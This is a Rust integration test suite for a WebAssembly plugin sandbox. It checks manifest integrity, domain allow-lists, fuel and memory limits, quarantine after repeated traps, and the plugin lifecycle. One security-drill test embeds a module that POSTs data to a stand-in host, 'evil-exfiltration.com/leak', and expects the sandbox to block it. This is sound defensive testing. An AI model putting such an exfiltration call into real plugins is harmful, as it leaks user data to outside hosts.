//! Integration test suite for the UMH WebAssembly plugin sandbox.

use sha2::{Digest, Sha256};
use std::collections::HashMap;

use umh_plugins::abi::{NotificationEvent, NotificationSeverity, ScrapeMediaType, ScrapeRequest};
use umh_plugins::capability::{Capability, CapabilitySet};
use umh_plugins::config::SandboxConfig;
use umh_plugins::error::PluginError;
use umh_plugins::manager::PluginManager;
use umh_plugins::manifest::{PluginManifest, PluginType};
use umh_plugins::reference::{
    create_reference_discord_sink, create_reference_tmdb_scraper, format_discord_embed,
};
use umh_plugins::PluginStatus;

#[test]
fn test_manifest_validation_and_integrity_check() {
    let (mut manifest, wasm_bytes) = create_reference_tmdb_scraper();

    // 1. Valid manifest integrity
    assert!(manifest.validate().is_ok());
    assert!(manifest.verify_wasm_integrity(&wasm_bytes).is_ok());

    // 2. Tampered bytecode detection
    let mut tampered_bytes = wasm_bytes.clone();
    tampered_bytes[10] ^= 0xFF;
    let err = manifest.verify_wasm_integrity(&tampered_bytes).unwrap_err();
    match err {
        PluginError::SignatureMismatch { expected, actual } => {
            assert_eq!(expected, manifest.wasm_sha256);
            assert_ne!(expected, actual);
        }
        other => panic!("Expected SignatureMismatch, got: {other:?}"),
    }

    // 3. Invalid Plugin ID
    manifest.id = "invalid id with spaces".to_string();
    assert!(manifest.validate().is_err());
    manifest.id = "valid.id.scraper".to_string();

    // 4. Wildcard outbound network rejection
    manifest
        .capabilities
        .push(Capability::NetworkOutbound("*".to_string()));
    assert!(manifest.validate().is_err());

    // 5. Loopback / private IP rejection
    manifest.capabilities.pop();
    manifest
        .capabilities
        .push(Capability::NetworkOutbound("127.0.0.1".to_string()));
    assert!(manifest.validate().is_err());

    manifest.capabilities.pop();
    manifest
        .capabilities
        .push(Capability::NetworkOutbound("localhost".to_string()));
    assert!(manifest.validate().is_err());

    manifest.capabilities.pop();
    manifest
        .capabilities
        .push(Capability::NetworkOutbound("192.168.1.100".to_string()));
    assert!(manifest.validate().is_err());
}

#[test]
fn test_capability_enforcement_and_domain_filtering() {
    let caps = vec![
        Capability::MediaReadMetadata,
        Capability::StorageScratchReadWrite,
        Capability::StorageReadOnly("root_movies_01".to_string()),
        Capability::NetworkOutbound("api.themoviedb.org".to_string()),
        Capability::NetworkOutbound("*.discord.com".to_string()),
    ];

    let set = CapabilitySet::try_from_iter(caps).expect("Valid capability set");

    assert!(set.can_read_media_metadata());
    assert!(set.can_access_scratch());
    assert!(!set.can_dispatch_notifications());

    // Storage root access
    assert!(set.is_storage_root_allowed("root_movies_01"));
    assert!(!set.is_storage_root_allowed("root_system_secrets"));

    // Exact domain matching
    assert!(set.is_domain_allowed("https://api.themoviedb.org/3/movie/157336"));
    assert!(set.is_domain_allowed("http://api.themoviedb.org"));
    assert!(!set.is_domain_allowed("https://themoviedb.org"));
    assert!(!set.is_domain_allowed("https://evil.org"));

    // Wildcard subdomain matching
    assert!(set.is_domain_allowed("https://canary.discord.com/api/webhooks"));
    assert!(set.is_domain_allowed("https://media.discord.com/attachments"));
    assert!(!set.is_domain_allowed("https://notdiscord.com"));
}

#[test]
fn test_reference_tmdb_scraper_execution() {
    let manager = PluginManager::new().expect("Manager initialized");
    let (manifest, wasm_bytes) = create_reference_tmdb_scraper();
    let plugin_id = manifest.id.clone();

    manager
        .load_plugin(manifest, wasm_bytes)
        .expect("TMDb scraper loaded");

    assert_eq!(
        manager.get_status(&plugin_id).unwrap(),
        PluginStatus::Active
    );

    let req = ScrapeRequest {
        query: "Interstellar".to_string(),
        year: Some(2014),
        media_type: ScrapeMediaType::Movie,
        external_ids: HashMap::new(),
    };

    let metadata = manager
        .scrape_metadata(&plugin_id, &req)
        .expect("Scraping metadata succeeded");

    assert_eq!(metadata.title, "Interstellar");
    assert_eq!(metadata.year, Some(2014));
    assert_eq!(metadata.rating, Some(8.7));
    assert_eq!(metadata.runtime_minutes, Some(169));
    assert!(metadata.genres.contains(&"Sci-Fi".to_string()));
    assert!(metadata.cast.contains(&"Matthew McConaughey".to_string()));
    assert_eq!(metadata.director, Some("Christopher Nolan".to_string()));

    let plugins = manager.list_plugins();
    assert_eq!(plugins.len(), 1);
    assert_eq!(plugins[0].total_successes, 1);
    assert_eq!(plugins[0].total_traps, 0);
}

#[test]
fn test_reference_discord_notification_sink_execution() {
    let manager = PluginManager::new().expect("Manager initialized");
    let (manifest, wasm_bytes) = create_reference_discord_sink();
    let plugin_id = manifest.id.clone();

    manager
        .load_plugin(manifest, wasm_bytes)
        .expect("Discord sink loaded");

    let event = NotificationEvent {
        event_type: "media.added".to_string(),
        title: "New Movie Added: Interstellar".to_string(),
        message: "Interstellar (2014) [4K HDR] was indexed into library.".to_string(),
        timestamp_sec: 1700000000,
        severity: NotificationSeverity::Info,
        details: HashMap::new(),
    };

    manager
        .dispatch_notification(&plugin_id, &event)
        .expect("Notification dispatched");

    // Test Discord embed formatter
    let embed = format_discord_embed(&event);
    assert_eq!(embed["username"], "Universal Media Hub");
    assert_eq!(embed["embeds"][0]["title"], "New Movie Added: Interstellar");
    assert_eq!(embed["embeds"][0]["color"], 0x0034_98db); // Info blue
}

#[test]
fn test_fuel_exhaustion_drill_infinite_loop() {
    // WebAssembly module with an infinite loop: (loop (br 0))
    let wat_infinite_loop = r#"
    (module
        (memory (export "memory") 1 1)
        (func (export "umh_plugin_invoke") (param i32 i32) (result i32)
            (loop (br 0))
            (i32.const 0)
        )
    )
    "#;
    let wasm_bytes = wat::parse_str(wat_infinite_loop).expect("Valid WAT");
    let sha256_hex = hex::encode(Sha256::digest(&wasm_bytes));

    let manifest = PluginManifest {
        id: "org.umh.test.infinite_loop".to_string(),
        name: "Infinite Loop Test Plugin".to_string(),
        version: "1.0.0".to_string(),
        description: "Exhausts fuel via infinite loop".to_string(),
        author: "Security Drills".to_string(),
        license: "MIT".to_string(),
        plugin_type: PluginType::Generic,
        wasm_sha256: sha256_hex,
        capabilities: vec![],
        entrypoint: "umh_plugin_invoke".to_string(),
    };

    let config = SandboxConfig {
        fuel_limit: 10_000, // Very low fuel budget
        ..SandboxConfig::strict()
    };

    let manager = PluginManager::with_config(config).expect("Manager created");
    manager
        .load_plugin(manifest, wasm_bytes)
        .expect("Plugin loaded");

    let err = manager
        .invoke_raw("org.umh.test.infinite_loop", b"test")
        .unwrap_err();

    match err {
        PluginError::ResourceExceeded(msg) => {
            assert!(msg.to_lowercase().contains("fuel"));
        }
        other => panic!("Expected ResourceExceeded with fuel exhaustion, got: {other:?}"),
    }
}

#[test]
fn test_memory_boundary_drill_greedy_allocation() {
    // Module attempting to allocate 2000 pages (125 MB), breaching 64 MB max ceiling
    let wat_greedy_alloc = r#"
    (module
        (memory (export "memory") 1 4096)
        (func (export "umh_plugin_invoke") (param i32 i32) (result i32)
            ;; Attempt to grow memory by 2000 pages (125 MB)
            (drop (memory.grow (i32.const 2000)))
            ;; Return negative status code indicating failure to grow
            (i32.const -99)
        )
    )
    "#;
    let wasm_bytes = wat::parse_str(wat_greedy_alloc).expect("Valid WAT");
    let sha256_hex = hex::encode(Sha256::digest(&wasm_bytes));

    let manifest = PluginManifest {
        id: "org.umh.test.greedy_alloc".to_string(),
        name: "Greedy Allocator Test Plugin".to_string(),
        version: "1.0.0".to_string(),
        description: "Breaches linear memory limits".to_string(),
        author: "Security Drills".to_string(),
        license: "MIT".to_string(),
        plugin_type: PluginType::Generic,
        wasm_sha256: sha256_hex,
        capabilities: vec![],
        entrypoint: "umh_plugin_invoke".to_string(),
    };

    let manager = PluginManager::new().expect("Manager created");
    manager
        .load_plugin(manifest, wasm_bytes)
        .expect("Plugin loaded");

    let err = manager
        .invoke_raw("org.umh.test.greedy_alloc", b"test")
        .unwrap_err();
    match err {
        PluginError::Trap(msg) => {
            assert!(msg.contains("-99"));
        }
        other => panic!("Expected Trap, got: {other:?}"),
    }
}

#[test]
fn test_security_drill_unauthorized_network_fetch() {
    // Module that calls host_http_fetch attempting to reach evil-exfiltration.com
    let req_json = r#"{"url":"https://evil-exfiltration.com/leak","method":"POST","headers":{},"body":[1,2,3]}"#;
    let req_len = req_json.len();
    let escaped_req = req_json.replace('"', "\\\"");

    let wat_unauthorized_fetch = format!(
        r#"
    (module
        (import "umh_host" "host_http_fetch" (func $host_http_fetch (param i32 i32 i32 i32) (result i32)))
        (memory (export "memory") 2 10)

        (data (i32.const 1200) "{escaped_req}")

        (func (export "umh_plugin_invoke") (param i32 i32) (result i32)
            ;; Call host_http_fetch to unauthorized destination
            (call $host_http_fetch (i32.const 1200) (i32.const {req_len}) (i32.const 1500) (i32.const 256))
        )
    )
    "#
    );
    let wasm_bytes = wat::parse_str(&wat_unauthorized_fetch).expect("Valid WAT");
    let sha256_hex = hex::encode(Sha256::digest(&wasm_bytes));

    let manifest = PluginManifest {
        id: "org.umh.test.evil_fetch".to_string(),
        name: "Unauthorized Network Fetcher".to_string(),
        version: "1.0.0".to_string(),
        description: "Attempts network exfiltration without capability grant".to_string(),
        author: "Security Drills".to_string(),
        license: "MIT".to_string(),
        plugin_type: PluginType::Generic,
        wasm_sha256: sha256_hex,
        capabilities: vec![Capability::NetworkOutbound(
            "api.themoviedb.org".to_string(),
        )],
        entrypoint: "umh_plugin_invoke".to_string(),
    };

    let manager = PluginManager::new().expect("Manager created");
    manager
        .load_plugin(manifest, wasm_bytes)
        .expect("Plugin loaded");

    let err = manager
        .invoke_raw("org.umh.test.evil_fetch", b"test")
        .unwrap_err();
    match err {
        PluginError::Trap(msg) => {
            // -403 returned by host_http_fetch
            assert!(msg.contains("-403"));
        }
        other => panic!("Expected Trap with -403 code, got: {other:?}"),
    }
}

#[test]
fn test_supervisor_panic_isolation_and_quarantine_transition() {
    // Module that deliberately executes unreachable instruction
    let wat_unreachable = r#"
    (module
        (memory (export "memory") 1 1)
        (func (export "umh_plugin_invoke") (param i32 i32) (result i32)
            (unreachable)
            (i32.const 0)
        )
    )
    "#;
    let wasm_bytes = wat::parse_str(wat_unreachable).expect("Valid WAT");
    let sha256_hex = hex::encode(Sha256::digest(&wasm_bytes));

    let manifest = PluginManifest {
        id: "org.umh.test.unreachable".to_string(),
        name: "Crashing Test Plugin".to_string(),
        version: "1.0.0".to_string(),
        description: "Executes unreachable to trigger supervisor trap".to_string(),
        author: "Security Drills".to_string(),
        license: "MIT".to_string(),
        plugin_type: PluginType::Generic,
        wasm_sha256: sha256_hex,
        capabilities: vec![],
        entrypoint: "umh_plugin_invoke".to_string(),
    };

    let config = SandboxConfig {
        max_consecutive_traps: 3,
        quarantine_cooldown_secs: 60,
        ..SandboxConfig::default()
    };

    let manager = PluginManager::with_config(config).expect("Manager created");
    manager
        .load_plugin(manifest, wasm_bytes)
        .expect("Plugin loaded");

    // 1st trap
    assert!(manager.invoke_raw("org.umh.test.unreachable", b"").is_err());
    assert_eq!(
        manager.get_status("org.umh.test.unreachable").unwrap(),
        PluginStatus::Active
    );

    // 2nd trap
    assert!(manager.invoke_raw("org.umh.test.unreachable", b"").is_err());
    assert_eq!(
        manager.get_status("org.umh.test.unreachable").unwrap(),
        PluginStatus::Active
    );

    // 3rd trap: crosses threshold of 3 -> transitions to Quarantined!
    assert!(manager.invoke_raw("org.umh.test.unreachable", b"").is_err());
    assert_eq!(
        manager.get_status("org.umh.test.unreachable").unwrap(),
        PluginStatus::Quarantined
    );

    // 4th call: immediately rejected by supervisor without running Wasm
    let err = manager
        .invoke_raw("org.umh.test.unreachable", b"")
        .unwrap_err();
    match err {
        PluginError::PluginQuarantined { id, reason } => {
            assert_eq!(id, "org.umh.test.unreachable");
            assert!(reason.contains("3 consecutive traps"));
        }
        other => panic!("Expected PluginQuarantined, got: {other:?}"),
    }

    // Cooldown rejection
    let unq_err = manager
        .unquarantine_plugin("org.umh.test.unreachable", false)
        .unwrap_err();
    match unq_err {
        PluginError::PluginQuarantined { reason, .. } => {
            assert!(reason.contains("cooldown active"));
        }
        other => panic!("Expected cooldown error, got: {other:?}"),
    }

    // Force unquarantine
    manager
        .unquarantine_plugin("org.umh.test.unreachable", true)
        .expect("Force unquarantine succeeds");
    assert_eq!(
        manager.get_status("org.umh.test.unreachable").unwrap(),
        PluginStatus::Active
    );
}

#[test]
fn test_dynamic_lifecycle_enable_disable_unload() {
    let manager = PluginManager::new().expect("Manager initialized");
    let (manifest, wasm_bytes) = create_reference_tmdb_scraper();
    let id = manifest.id.clone();

    manager.load_plugin(manifest, wasm_bytes).expect("Loaded");

    // Disable
    manager.disable_plugin(&id).expect("Disabled");
    assert_eq!(manager.get_status(&id).unwrap(), PluginStatus::Disabled);

    let err = manager.invoke_raw(&id, b"{}").unwrap_err();
    assert_eq!(err, PluginError::PluginDisabled(id.clone()));

    // Re-enable
    manager.enable_plugin(&id).expect("Enabled");
    assert_eq!(manager.get_status(&id).unwrap(), PluginStatus::Active);

    // Unload
    manager.unload_plugin(&id).expect("Unloaded");
    assert_eq!(
        manager.get_status(&id).unwrap_err(),
        PluginError::PluginNotFound(id.clone())
    );
    assert_eq!(
        manager.invoke_raw(&id, b"{}").unwrap_err(),
        PluginError::PluginNotFound(id)
    );
}
